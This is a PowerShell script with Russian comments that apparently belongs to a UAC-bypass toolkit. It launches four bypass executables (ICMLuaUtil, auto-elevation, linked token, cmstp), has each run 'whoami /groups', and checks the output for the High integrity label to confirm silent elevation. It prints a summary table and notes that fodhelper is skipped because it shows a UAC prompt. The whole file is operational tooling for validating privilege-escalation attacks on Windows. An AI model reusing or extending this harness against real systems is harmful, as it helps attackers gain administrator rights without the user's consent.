# test_all.ps1 — прогоняет методы обхода и печатает сводку.
# Каждый тест пишет whoami /groups во временный файл и проверяет HIGH-метку.
$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $MyInvocation.MyCommand.Path
$work = Join-Path $env:TEMP ("uac_test_" + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $work -Force | Out-Null

function Test-High([string]$proof) {
    if (-not (Test-Path $proof)) { return $false }
    return [bool](Select-String -Path $proof -Pattern 'S-1-16-12288' -Quiet)
}

function Run-Method([string]$name, [string]$exe, [string]$args) {
    $proof = Join-Path $work ($name + '.txt')
    $cmd = "cmd.exe /c whoami /groups > `"$proof`""
    $full = Join-Path $root $exe
    if (-not (Test-Path $full)) {
        return [pscustomobject]@{ Метод=$name; Результат='НЕТ СБОРКИ'; Детали='' }
    }
    try {
        if ($args) { & $full $args $cmd 2>&1 | Out-Null }
        else       { & $full $cmd 2>&1 | Out-Null }
        $exit = $LASTEXITCODE
    } catch { $exit = -1 }
    Start-Sleep -Milliseconds 900
    $high = Test-High $proof
    $res = if ($high) { 'HIGH' } else { 'нет' }
    return [pscustomobject]@{ Метод=$name; Результат=$res; Детали=("exit=$exit") }
}

$results = @()
$results += Run-Method '01_icmlua'  '01_icmlua\icmlua.exe'        '--hide'
$results += Run-Method '05_auto'    '05_auto\uacbypass.exe'       ''
$results += Run-Method '02_linked'  '02_linkedtoken\linkedtoken.exe' ''
$results += Run-Method '04_cmstp'   '04_cmstp\cmstp_bypass.exe'   ''

Write-Host ''
Write-Host '=== Сводка ===' -ForegroundColor Cyan
$results | Format-Table -AutoSize | Out-String -Width 120 | Write-Host

Remove-Item $work -Recurse -Force -ErrorAction SilentlyContinue
Write-Host '03_fodhelper не запускается намеренно: на этой сборке он поднимает окно UAC.'
